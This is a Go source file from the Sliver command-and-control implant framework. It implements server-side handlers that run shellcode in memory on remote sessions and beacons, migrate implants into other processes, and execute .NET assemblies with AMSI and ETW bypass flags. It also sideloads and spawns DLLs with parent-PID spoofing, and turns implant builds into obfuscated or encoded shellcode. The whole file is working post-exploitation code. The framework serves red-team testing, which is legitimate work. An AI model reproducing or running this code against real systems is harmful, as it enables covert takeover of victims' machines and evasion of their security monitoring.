package rpc

/*
	Sliver Implant Framework
	Copyright (C) 2019  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

import (
	"bytes"
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"strings"

	"github.com/Binject/debug/pe"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/bishopfox/sliver/server/codenames"
	"github.com/bishopfox/sliver/server/core"
	"github.com/bishopfox/sliver/server/db"
	"github.com/bishopfox/sliver/server/db/models"
	shellcodeencoders "github.com/bishopfox/sliver/server/encoders/shellcode"
	"github.com/bishopfox/sliver/server/generate"
	"github.com/bishopfox/sliver/server/log"
	"github.com/bishopfox/sliver/util"

	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
	"google.golang.org/protobuf/proto"
)

var (
	tasksLog = log.NamedLogger("rpc", "tasks")
)

// Task - Execute shellcode in-memory
func (rpc *Server) Task(ctx context.Context, req *sliverpb.TaskReq) (*sliverpb.Task, error) {
	resp := &sliverpb.Task{Response: &commonpb.Response{}}
	err := rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, rpcError(err)
	}
	return resp, nil
}

// Migrate - Migrate to a new process on the remote system (Windows only)
func (rpc *Server) Migrate(ctx context.Context, req *clientpb.MigrateReq) (*sliverpb.Migrate, error) {
	var sc []byte
	var session *core.Session
	var beacon *clientpb.Beacon
	var dbBeacon *models.Beacon
	var err error

	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	if !req.Request.Async { // is this a session?
		session = core.Sessions.Get(req.Request.SessionID)
		if session == nil {
			return nil, ErrInvalidSessionID
		}
	} else { // then it must be a beacon
		dbBeacon, err = db.BeaconByID(req.Request.BeaconID)
		if err != nil {
			tasksLog.Errorf("%s", err)
			return nil, ErrDatabaseFailure
		}
		beacon = dbBeacon.ToProtobuf()
		if beacon == nil {
			return nil, ErrInvalidBeaconID
		}
	}

	name := req.Name
	if name == "" {
		name, err = codenames.GetCodename()
		if err != nil {
			return nil, rpcError(err)
		}
	} else if err := util.AllowedName(name); err != nil {
		return nil, status.Error(codes.InvalidArgument, err.Error())
	}
	sc, arch, err := getSliverShellcode(name)
	if err != nil {
		generated, generateErr := rpc.generateOnDemandShellcode(ctx, name, req.Config, true)
		err = generateErr
		if err != nil {
			return nil, err
		}
		sc = generated.GetFile().GetData()
		arch = req.Config.GOARCH
	}

	if len(sc) < 1 {
		return nil, status.Error(codes.OutOfRange, "shellcode is zero bytes")
	}

	if req.Encoder != clientpb.ShellcodeEncoder_NONE {
		encoderName, ok := shellcodeEncoderNames[req.Encoder]
		if !ok {
			return nil, status.Error(codes.InvalidArgument, "Unknown encoder")
		}

		normalizedArch := normalizeShellcodeArch(arch)
		if normalizedArch == "" {
			return nil, status.Error(codes.InvalidArgument, "Unknown architecture")
		}

		encoderArchs := shellcodeencoders.ShellcodeEncoders[normalizedArch]
		if encoderArchs == nil {
			return nil, status.Error(codes.InvalidArgument, fmt.Sprintf("Unknown architecture: %s", normalizedArch))
		}
		encoder := encoderArchs[encoderName]
		if encoder == nil {
			return nil, status.Error(codes.InvalidArgument, fmt.Sprintf("Encoder %s not supported for architecture %s", encoderName, normalizedArch))
		}

		encoded, err := encoder.Encode(sc, shellcodeencoders.ShellcodeEncoderArgs{
			Iterations: 1,
			BadChars:   []byte{},
		})
		if err != nil {
			return nil, status.Error(codes.Internal, fmt.Sprintf("Failed to encode shellcode (%s)", err))
		}
		sc = encoded
	}

	migrateReq := &sliverpb.InvokeMigrateReq{
		Request:  req.Request,
		Data:     sc,
		Pid:      req.Pid,
		ProcName: req.ProcName,
	}

	resp := &sliverpb.Migrate{Response: &commonpb.Response{}}
	err = rpc.GenericHandler(migrateReq, resp)

	if err != nil {
		return nil, rpcError(err)
	}

	return resp, nil
}

// ExecuteAssembly - Execute a .NET assembly on the remote system in-memory (Windows only)
func (rpc *Server) ExecuteAssembly(ctx context.Context, req *sliverpb.ExecuteAssemblyReq) (*sliverpb.ExecuteAssembly, error) {
	var session *core.Session
	var beacon *clientpb.Beacon
	var dbBeacon *models.Beacon
	var err error

	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	if !req.Request.Async {
		session = core.Sessions.Get(req.Request.SessionID)
		if session == nil {
			return nil, ErrInvalidSessionID
		}
	} else {
		dbBeacon, err = db.BeaconByID(req.Request.BeaconID)
		if err != nil {
			tasksLog.Errorf("%s", err)
			return nil, ErrDatabaseFailure
		}
		beacon = dbBeacon.ToProtobuf()
		if beacon == nil {
			return nil, ErrInvalidBeaconID
		}
	}

	shellcode, err := generate.DonutFromAssembly(
		req.Assembly,
		req.IsDLL,
		req.Arch,
		strings.Join(req.Arguments, " "),
		req.Method,
		req.ClassName,
		req.AppDomain,
		req.Runtime,
	)
	if err != nil {
		tasksLog.Errorf("Execute assembly failed: %s", err)
		return nil, status.Error(codes.InvalidArgument, err.Error())
	}

	resp := &sliverpb.ExecuteAssembly{Response: &commonpb.Response{}}
	if req.InProcess {
		tasksLog.Infof("Executing assembly in-process")
		invokeInProcExecAssembly := &sliverpb.InvokeInProcExecuteAssemblyReq{
			Data:       req.Assembly,
			Runtime:    req.Runtime,
			Arguments:  req.Arguments,
			AmsiBypass: req.AmsiBypass,
			EtwBypass:  req.EtwBypass,
			Request:    req.Request,
		}
		err = rpc.GenericHandler(invokeInProcExecAssembly, resp)
	} else {
		invokeExecAssembly := &sliverpb.InvokeExecuteAssemblyReq{
			Data:        shellcode,
			Process:     req.Process,
			Request:     req.Request,
			PPid:        req.PPid,
			ProcessArgs: req.ProcessArgs,
		}
		err = rpc.GenericHandler(invokeExecAssembly, resp)

	}
	if err != nil {
		return nil, rpcError(err)
	}
	return resp, nil
}

// Sideload - Sideload a DLL on the remote system (Windows only)
func (rpc *Server) Sideload(ctx context.Context, req *sliverpb.SideloadReq) (*sliverpb.Sideload, error) {
	var (
		session  *core.Session
		beacon   *clientpb.Beacon
		dbBeacon *models.Beacon
		err      error
		arch     string
	)

	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	if !req.Request.Async {
		session = core.Sessions.Get(req.Request.SessionID)
		if session == nil {
			return nil, ErrInvalidSessionID
		}
		arch = session.Arch
	} else {
		dbBeacon, err = db.BeaconByID(req.Request.BeaconID)
		if err != nil {
			msfLog.Errorf("%s", err)
			return nil, ErrDatabaseFailure
		}
		beacon = dbBeacon.ToProtobuf()
		if beacon == nil {
			return nil, ErrInvalidBeaconID
		}
		arch = beacon.Arch
	}

	if getOS(session, beacon) == "windows" {
		shellcode, err := generate.DonutShellcodeFromPE(req.Data, arch, false, strings.Join(req.Args, " "), "", req.EntryPoint, req.IsDLL, req.IsUnicode, false, nil)
		if err != nil {
			tasksLog.Errorf("Sideload failed: %s", err)
			return nil, status.Error(codes.InvalidArgument, err.Error())
		}
		req = &sliverpb.SideloadReq{
			Request:     req.Request,
			Data:        shellcode,
			ProcessName: req.ProcessName,
			Kill:        req.Kill,
			PPid:        req.PPid,
			ProcessArgs: req.ProcessArgs,
		}
	}
	resp := &sliverpb.Sideload{Response: &commonpb.Response{}}
	err = rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, rpcError(err)
	}
	return resp, nil
}

// SpawnDll - Spawn a DLL on the remote system (Windows only)
func (rpc *Server) SpawnDll(ctx context.Context, req *sliverpb.InvokeSpawnDllReq) (*sliverpb.SpawnDll, error) {
	var session *core.Session
	var beacon *clientpb.Beacon
	var dbBeacon *models.Beacon
	var err error

	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	if !req.Request.Async {
		session = core.Sessions.Get(req.Request.SessionID)
		if session == nil {
			return nil, ErrInvalidSessionID
		}
	} else {
		dbBeacon, err = db.BeaconByID(req.Request.BeaconID)
		if err != nil {
			msfLog.Errorf("%s", err)
			return nil, ErrDatabaseFailure
		}
		beacon = dbBeacon.ToProtobuf()
		if beacon == nil {
			return nil, ErrInvalidBeaconID
		}
	}

	resp := &sliverpb.SpawnDll{Response: &commonpb.Response{}}
	offset, err := getExportOffsetFromMemory(req.Data, req.EntryPoint)
	if err != nil {
		return nil, status.Error(codes.InvalidArgument, err.Error())
	}
	spawnDLLReq := &sliverpb.SpawnDllReq{
		Data:        req.Data,
		Offset:      offset,
		ProcessName: req.ProcessName,
		Args:        req.Args,
		Request:     req.Request,
		Kill:        req.Kill,
		PPid:        req.PPid,
		ProcessArgs: req.ProcessArgs,
	}
	err = rpc.GenericHandler(spawnDLLReq, resp)
	if err != nil {
		return nil, rpcError(err)
	}
	return resp, nil
}

func getOS(session *core.Session, beacon *clientpb.Beacon) string {
	if session != nil {
		return session.OS
	}
	if beacon != nil {
		return beacon.OS
	}
	return ""
}

// generateOnDemandShellcode uses the same frozen local core and transform
// pipeline as operator generation. The resulting build is saved for implant
// authentication and its final bytes are retained in a build record.
func (rpc *Server) generateOnDemandShellcode(ctx context.Context, preferredName string,
	source *clientpb.ImplantConfig, obfuscate bool) (*clientpb.Generate, error) {
	if err := util.AllowedName(preferredName); err != nil {
		return nil, status.Error(codes.InvalidArgument, err.Error())
	}
	config, err := onDemandShellcodeConfig(source, obfuscate)
	if err != nil {
		return nil, status.Error(codes.InvalidArgument, err.Error())
	}
	name, err := uniqueTaskBuildName(preferredName, taskBuildNameExists)
	if err != nil {
		return nil, rpcError(err)
	}
	generated, err := rpc.Generate(ctx, &clientpb.GenerateReq{Name: name, Config: config})
	if err != nil {
		return nil, err
	}
	if generated.GetImplantBuildID() == "" || len(generated.GetFile().GetData()) == 0 {
		return nil, status.Error(codes.Internal, "on-demand shellcode build returned no saved artifact")
	}
	return generated, nil
}

func onDemandShellcodeConfig(source *clientpb.ImplantConfig, obfuscate bool) (*clientpb.ImplantConfig, error) {
	if source == nil {
		return nil, fmt.Errorf("missing implant config")
	}
	config := proto.Clone(source).(*clientpb.ImplantConfig)
	config.ID = "" // Compile the requested shellcode instead of reloading the old saved format.
	config.ImplantBuilds = nil
	config.Format = clientpb.OutputFormat_SHELLCODE
	config.IsShellcode = true
	config.IsSharedLib = false
	config.IsService = false
	config.ObfuscateSymbols = obfuscate
	config.ShellcodeEncoder = clientpb.ShellcodeEncoder_NONE // Task consumers require raw shellcode.
	config.SGNEnabled = false
	if len(config.Exports) == 0 {
		config.Exports = []string{"StartW"}
	}
	return config, nil
}

func taskBuildNameExists(name string) (bool, error) {
	if _, err := db.ImplantBuildByName(name); err == nil {
		return true, nil
	} else if !errors.Is(err, db.ErrRecordNotFound) {
		return false, err
	}
	if _, err := db.ResourceIDByName(name); err == nil {
		return true, nil
	} else if !errors.Is(err, db.ErrRecordNotFound) {
		return false, err
	}
	return false, nil
}

// Always suffix the source session name so concurrent tasks do not compete
// for the same unsuffixed build name, even when it is currently unused.
func uniqueTaskBuildName(preferred string, exists func(string) (bool, error)) (string, error) {
	if err := util.AllowedName(preferred); err != nil {
		return "", err
	}
	if exists == nil {
		return "", fmt.Errorf("missing build name lookup")
	}
	for attempt := 0; attempt < 8; attempt++ {
		id := strings.ReplaceAll(models.NewUUID().String(), "-", "")
		candidate := preferred + "_" + id
		used, err := exists(candidate)
		if err != nil {
			return "", err
		}
		if !used {
			return candidate, nil
		}
	}
	return "", fmt.Errorf("could not allocate a unique on-demand build name")
}

// Utility functions
func getSliverShellcode(name string) ([]byte, string, error) {
	var data []byte
	build, err := db.ImplantBuildByName(name)
	if err != nil {
		return nil, "", err
	}

	config, err := db.ImplantConfigByID(build.ImplantConfigID)
	if err != nil {
		return nil, "", err
	}

	switch config.Format {

	case clientpb.OutputFormat_SHELLCODE:
		fileData, err := generate.ImplantFileFromBuild(build)
		if err != nil {
			return []byte{}, "", err
		}
		data = fileData

	case clientpb.OutputFormat_EXECUTABLE:
		// retrieve EXE from db
		fileData, err := generate.ImplantFileFromBuild(build)
		rpcLog.Debugf("Found implant. Len: %d\n", len(fileData))
		if err != nil {
			return []byte{}, "", err
		}
		data, err = generate.DonutShellcodeFromPE(fileData, config.GOARCH, false, "", "", "", false, false, false, config.ShellcodeConfig)
		if err != nil {
			rpcLog.Errorf("DonutShellcodeFromPE error: %v\n", err)
			return []byte{}, "", err
		}

	case clientpb.OutputFormat_SHARED_LIB:
		// retrieve DLL from db
		fileData, err := generate.ImplantFileFromBuild(build)
		if err != nil {
			return []byte{}, "", err
		}
		data, err = generate.ShellcodeRDIFromBytes(fileData, "StartW", "")
		if err != nil {
			return []byte{}, "", err
		}

	case clientpb.OutputFormat_SERVICE:
		fallthrough
	default:
		err = fmt.Errorf("no existing shellcode found")
	}

	return data, config.GOARCH, err
}

// ExportDirectory - stores the Export data
type ExportDirectory struct {
	Characteristics       uint32
	TimeDateStamp         uint32
	MajorVersion          uint16
	MinorVersion          uint16
	Name                  uint32
	Base                  uint32
	NumberOfFunctions     uint32
	NumberOfNames         uint32
	AddressOfFunctions    uint32 // RVA from base of image
	AddressOfNames        uint32 // RVA from base of image
	AddressOfNameOrdinals uint32 // RVA from base of image
}

func rvaToFoa(rva uint32, pefile *pe.File) uint32 {
	var offset uint32
	for _, section := range pefile.Sections {
		if rva >= section.SectionHeader.VirtualAddress && rva <= section.SectionHeader.VirtualAddress+section.SectionHeader.Size {
			offset = section.SectionHeader.Offset + (rva - section.SectionHeader.VirtualAddress)
		}
	}
	return offset
}

func getFuncName(index uint32, rawData []byte, fpe *pe.File) (string, error) {
	if uint64(index)+4 > uint64(len(rawData)) {
		return "", errors.New("export name pointer is outside DLL data")
	}
	nameRva := binary.LittleEndian.Uint32(rawData[index:])
	nameFOA := rvaToFoa(nameRva, fpe)
	if uint64(nameFOA) >= uint64(len(rawData)) {
		return "", errors.New("export name is outside DLL data")
	}
	funcNameBytes, err := bytes.NewBuffer(rawData[nameFOA:]).ReadBytes(0)
	if err != nil {
		return "", fmt.Errorf("read export name: %w", err)
	}
	funcName := string(funcNameBytes[:len(funcNameBytes)-1])
	return funcName, nil
}

func getOrdinal(index uint32, rawData []byte, fpe *pe.File, funcArrayFoa uint32) uint32 {
	ordRva := binary.LittleEndian.Uint16(rawData[index:])
	funcArrayIndex := funcArrayFoa + uint32(ordRva)*8
	funcRVA := binary.LittleEndian.Uint32(rawData[funcArrayIndex:])
	funcOffset := rvaToFoa(funcRVA, fpe)
	return funcOffset
}

// func getExportOffsetFromFile(filepath string, exportName string) (funcOffset uint32, err error) {
// 	rawData, err := os.ReadFile(filepath)
// 	if err != nil {
// 		return 0, err
// 	}
// 	handle, err := os.Open(filepath)
// 	if err != nil {
// 		return 0, err
// 	}
// 	defer handle.Close()
// 	fpe, _ := pe.NewFile(handle)
// 	var exportDirectoryRVA uint32
// 	switch (fpe.OptionalHeader).(type) {
// 	case *pe.OptionalHeader32:
// 		exportDirectoryRVA = fpe.OptionalHeader.(*pe.OptionalHeader32).DataDirectory[pe.IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress
// 	case *pe.OptionalHeader64:
// 		exportDirectoryRVA = fpe.OptionalHeader.(*pe.OptionalHeader64).DataDirectory[pe.IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress
// 	}
// 	var offset = rvaToFoa(exportDirectoryRVA, fpe)
// 	exportDir := ExportDirectory{}
// 	buff := &bytes.Buffer{}
// 	buff.Write(rawData[offset:])
// 	err = binary.Read(buff, binary.LittleEndian, &exportDir)
// 	if err != nil {
// 		return 0, err
// 	}
// 	current := exportDir.AddressOfNames
// 	nameArrayFOA := rvaToFoa(exportDir.AddressOfNames, fpe)
// 	ordinalArrayFOA := rvaToFoa(exportDir.AddressOfNameOrdinals, fpe)
// 	funcArrayFoa := rvaToFoa(exportDir.AddressOfFunctions, fpe)

// 	for i := uint32(0); i < exportDir.NumberOfNames; i++ {
// 		index := nameArrayFOA + i*8
// 		name := getFuncName(index, rawData, fpe)
// 		if strings.Contains(name, exportName) {
// 			ordIndex := ordinalArrayFOA + i*2
// 			funcOffset = getOrdinal(ordIndex, rawData, fpe, funcArrayFoa)
// 		}
// 		current += uint32(binary.Size(i))
// 	}

// 	return
// }

func getExportOffsetFromMemory(rawData []byte, exportName string) (funcOffset uint32, err error) {
	peReader := bytes.NewReader(rawData)
	fpe, err := pe.NewFile(peReader)
	if err != nil {
		return 0, err
	}

	var exportDirectoryRVA uint32
	switch (fpe.OptionalHeader).(type) {
	case *pe.OptionalHeader32:
		exportDirectoryRVA = fpe.OptionalHeader.(*pe.OptionalHeader32).DataDirectory[pe.IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress
	case *pe.OptionalHeader64:
		exportDirectoryRVA = fpe.OptionalHeader.(*pe.OptionalHeader64).DataDirectory[pe.IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress
	}
	var offset = rvaToFoa(exportDirectoryRVA, fpe)
	exportDir := ExportDirectory{}
	buff := &bytes.Buffer{}
	buff.Write(rawData[offset:])
	err = binary.Read(buff, binary.LittleEndian, &exportDir)
	if err != nil {
		return 0, err
	}
	current := exportDir.AddressOfNames
	nameArrayFOA := rvaToFoa(exportDir.AddressOfNames, fpe)
	ordinalArrayFOA := rvaToFoa(exportDir.AddressOfNameOrdinals, fpe)
	funcArrayFoa := rvaToFoa(exportDir.AddressOfFunctions, fpe)

	for i := uint32(0); i < exportDir.NumberOfNames; i++ {
		index := nameArrayFOA + i*8
		name, err := getFuncName(index, rawData, fpe)
		if err != nil {
			return 0, err
		}
		if strings.Contains(name, exportName) {
			ordIndex := ordinalArrayFOA + i*2
			funcOffset = getOrdinal(ordIndex, rawData, fpe, funcArrayFoa)
		}
		current += uint32(binary.Size(i))
	}

	return
}
